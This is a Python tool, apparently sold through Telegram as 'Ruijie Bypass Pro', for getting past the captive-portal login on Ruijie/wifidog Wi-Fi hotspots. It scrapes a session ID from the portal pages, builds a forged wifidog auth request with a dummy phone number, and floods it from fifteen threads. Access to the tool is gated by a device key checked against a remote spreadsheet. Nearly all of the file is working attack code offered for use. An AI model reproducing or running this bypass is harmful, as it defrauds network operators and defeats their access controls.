import requests
import re
import urllib3
import time
import threading
import logging
import random
import os
import sys
import json
import subprocess
from datetime import datetime
from urllib.parse import urlparse, parse_qs, urljoin

# SSL Warning ပိတ်ခြင်း
urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

# ===============================
# CONFIG & SETTINGS
# ===============================
PING_THREADS = 15
MIN_INTERVAL = 0.001
MAX_INTERVAL = 0.01
DEBUG = False

# Google Sheets ID
SHEET_ID = "114uZK0t6csaet28GXuojavKecxsArRSvi2AYV1_xotQ"
SHEET_CSV_URL = f"https://docs.google.com/spreadsheets/d/{SHEET_ID}/export?format=csv&gid=0"
CACHE_FILE = ".sys_cache.json"

# Headers - Browser တစ်ခုလို ဟန်ဆောင်ရန် (fine.py မှ စနစ်သစ်)
HEADERS = {
    'User-Agent': 'Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Mobile Safari/537.36',
    'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,*/*;q=0.8',
    'Connection': 'keep-alive'
}

# ===============================
# COLOR SYSTEM
# ===============================
RED = "\033[1;91m"
GREEN = "\033[1;92m"
YELLOW = "\033[1;93m"
BLUE = "\033[1;94m"
MAGENTA = "\033[1;95m"
CYAN = "\033[1;96m"
WHITE = "\033[1;97m"
RESET = "\033[0m"

stop_event = threading.Event()
CURRENT_EXPIRY_DISPLAY = "Syncing..."

# ===============================
# SYSTEM UTILS (UNIQUE KEY GENERATOR)
# ===============================
def get_system_key():
    """ဖုန်းတစ်လုံးစီအတွက် မတူညီသော Android ID ကို အခြေခံ၍ Key ထုတ်ပေးခြင်း"""
    try:
        cmd = "settings get secure android_id"
        device_id = subprocess.check_output(cmd, shell=True).decode().strip()
        
        if not device_id or device_id == "null":
            cmd = "getprop ro.serialno"
            device_id = subprocess.check_output(cmd, shell=True).decode().strip()

        if device_id and device_id != "unknown":
            return f"TK-{device_id[-8:]}".upper()
        else:
            import getpass
            uid = os.getuid() if hasattr(os, 'getuid') else "0000"
            return f"TK-{uid}".upper()
    except:
        return "TK-UNK-DEV"

def check_real_internet():
    try:
        # fine.py အတိုင်း headers ထည့်ပြီး စစ်ဆေးသည်
        requests.get("http://www.google.com", timeout=3, headers=HEADERS)
        return True
    except:
        return False

# ===============================
# REAL-TIME AUTH & VALIDATION
# ===============================
def validate_key_remote():
    global CURRENT_EXPIRY_DISPLAY
    my_key = get_system_key()
    
    try:
        response = requests.get(SHEET_CSV_URL, timeout=5)
        if response.status_code == 200:
            lines = response.text.strip().split('\n')
            found = False
            for line in lines:
                data = line.split(',')
                if len(data) >= 2:
                    sheet_key = data[0].strip().strip('"')
                    expiry_str = data[1].strip().strip('"')
                    
                    if sheet_key == my_key:
                        found = True
                        is_ok, msg = validate_time(expiry_str)
                        if is_ok:
                            save_cache(my_key, expiry_str)
                            return True, msg
                        else:
                            return False, f"{RED}Expired"
            if not found:
                return False, f"{RED}Key Revoked by Admin"
    except:
        cache = load_cache()
        if cache and cache['key'] == my_key:
            return validate_time(cache['expiry'])
            
    return False, "Connection Error"

def validate_time(expiry_str):
    global CURRENT_EXPIRY_DISPLAY
    try:
        if expiry_str.upper() == "LIFETIME":
            CURRENT_EXPIRY_DISPLAY = "LIFETIME"
            return True, "Lifetime Access"
            
        expiry_date = datetime.strptime(expiry_str, "%Y-%m-%d %H:%M")
        now = datetime.now()
        if now < expiry_date:
            remaining = expiry_date - now
            days = remaining.days
            hours, rem = divmod(remaining.seconds, 3600)
            minutes, seconds = divmod(rem, 60)
            CURRENT_EXPIRY_DISPLAY = f"{days}d {hours}h {minutes}m {seconds}s"
            return True, f"{GREEN}Active"
        else:
            CURRENT_EXPIRY_DISPLAY = "EXPIRED"
            return False, "Key Expired"
    except:
        CURRENT_EXPIRY_DISPLAY = "LIFETIME"
        return True, "Lifetime Access"

def save_cache(key, expiry):
    try:
        with open(CACHE_FILE, "w") as f:
            json.dump({"key": key, "expiry": expiry, "last_check": str(datetime.now())}, f)
    except: pass

def load_cache():
    if os.path.exists(CACHE_FILE):
        try:
            with open(CACHE_FILE, "r") as f: return json.load(f)
        except: return None
    return None

# ===============================
# UI & ENGINE
# ===============================
def banner():
    os.system('clear' if os.name == 'posix' else 'cls')
    print(f"""{MAGENTA}
  _____ _   _ ____  ____   ___    ____  _____  
 |_   _| | | |  _ \| __ ) / _ \  |  _ \| ____| 
   | | | | | | |_) |  _ \| | | | | |_) |  _|   
   | | | |_| |  _ <| |_) | |_| | |  __/| |___  
   |_|  \___/|_| \_\____/ \___/  |_|   |_____| 
    {CYAN}>> RUIJIE BYPASS PRO - TURBO V3 (ULTRA) <<{RESET}
    {YELLOW}Dev: @darkm998 | {CYAN}Key: {WHITE}{get_system_key()}
    {BLUE}Status: {GREEN}PREMIUM {MAGENTA}| {YELLOW}Time Left: {WHITE}{CURRENT_EXPIRY_DISPLAY}{RESET}
    {CYAN}-----------------------------------------------{RESET}""")

def turbo_ping(auth_link, sid):
    session = requests.Session()
    # fine.py မှ HEADERS စနစ်ကို သုံးသည်
    session.headers.update(HEADERS)
    adapter = requests.adapters.HTTPAdapter(pool_connections=PING_THREADS, pool_maxsize=PING_THREADS)
    session.mount('http://', adapter)
    
    while not stop_event.is_set():
        try:
            start = time.time()
            resp = session.get(auth_link, timeout=2, verify=False)
            lat = (time.time() - start) * 1000
            
            print(f"{GREEN}⚡[TURBO]{RESET} {WHITE}SID:{sid[:8]} {CYAN}|{RESET} {MAGENTA}Lat:{lat:.1f}ms{RESET} {CYAN}|{RESET} {GREEN}SPEED:MAX{RESET}   ", end="\r")
        except:
            pass
        time.sleep(random.uniform(MIN_INTERVAL, MAX_INTERVAL))

def start_engine():
    last_auth_check = 0
    
    while not stop_event.is_set():
        if time.time() - last_auth_check > 10:
            is_ok, msg = validate_key_remote()
            if not is_ok:
                print(f"\n{RED}[!] Access Terminated: {msg}{RESET}")
                stop_event.set()
                sys.exit()
            last_auth_check = time.time()
            banner()

        test_url = "http://connectivitycheck.gstatic.com/generate_204"
        try:
            # fine.py ပါ logic အတိုင်း headers ထည့်ပြီး scan ဖတ်သည်
            r = requests.get(test_url, headers=HEADERS, allow_redirects=True, timeout=5)
            if r.url == test_url:
                time.sleep(2)
                continue

            portal_url = r.url
            parsed_portal = urlparse(portal_url)
            
            # Step 1: Portal Page ကို ဝင်မယ်
            r1 = requests.get(portal_url, headers=HEADERS, verify=False, timeout=5)
            
            # Step 2: Redirect URL ကို ရှာမယ်
            path_match = re.search(r"location\.href\s*=\s*['\"]([^'\"]+)['\"]", r1.text)
            next_url = urljoin(portal_url, path_match.group(1)) if path_match else portal_url
            
            # Step 3: Session ID ကို နည်းလမ်းမျိုးစုံနဲ့ ရှာမယ် (fine.py မှ logic အသစ်)
            r2 = requests.get(next_url, headers=HEADERS, verify=False, timeout=5)
            
            # နည်းလမ်း (က) - URL Parameter ထဲမှာ ရှာမယ်
            sid = parse_qs(urlparse(r2.url).query).get('sessionId', [None])[0]
            
            # နည်းလမ်း (ခ) - HTML Body ထဲမှာ Regex နဲ့ ထပ်ရှာမယ်
            if not sid:
                sid_match = re.search(r'sessionId\s*[:=]\s*["\']([^"\']+)["\']', r2.text)
                if sid_match:
                    sid = sid_match.group(1)
            
            if sid:
                params = parse_qs(parsed_portal.query)
                gw_addr = params.get('gw_address', ['192.168.60.1'])[0]
                gw_port = params.get('gw_port', ['2060'])[0]
                # star.py မူရင်း phonenumber parameter ကို ထိန်းသိမ်းထားသည်
                auth_link = f"http://{gw_addr}:{gw_port}/wifidog/auth?token={sid}&phonenumber=12345"

                for _ in range(PING_THREADS):
                    threading.Thread(target=turbo_ping, args=(auth_link, sid), daemon=True).start()
                
                while not stop_event.is_set():
                    if not check_real_internet(): break
                    time.sleep(5)
                    validate_key_remote()
                    banner()
            else:
                if DEBUG: print(f"{RED}[!] SID Not Found. Debug: {r2.text[:100]}{RESET}")
                time.sleep(2)
        except:
            time.sleep(2)

if __name__ == "__main__":
    try:
        ok, message = validate_key_remote()
        
        if ok:
            start_engine()
        else:
            os.system('clear' if os.name == 'posix' else 'cls')
            print(f"{RED}==============================================={RESET}")
            print(f"{YELLOW}       ACCESS DENIED / KEY NOT FOUND{RESET}")
            print(f"{RED}==============================================={RESET}")
            print(f"\n{CYAN}Your Device Key:{RESET} {WHITE}{get_system_key()}{RESET}")
            print(f"{MAGENTA}Status:{RESET} {message}")
            print(f"\n{YELLOW}How to Active:{RESET}")
            print(f"1. Copy your Device Key above.")
            print(f"2. Send it to the developer to get access.")
            print(f"3. Telegram: {GREEN}https://t.me/darkm998{RESET}")
            print(f"\n{RED}-----------------------------------------------{RESET}")
            sys.exit()
            
    except KeyboardInterrupt:
        stop_event.set()
        print(f"\n{RED}Turbo Engine Stopped.{RESET}")
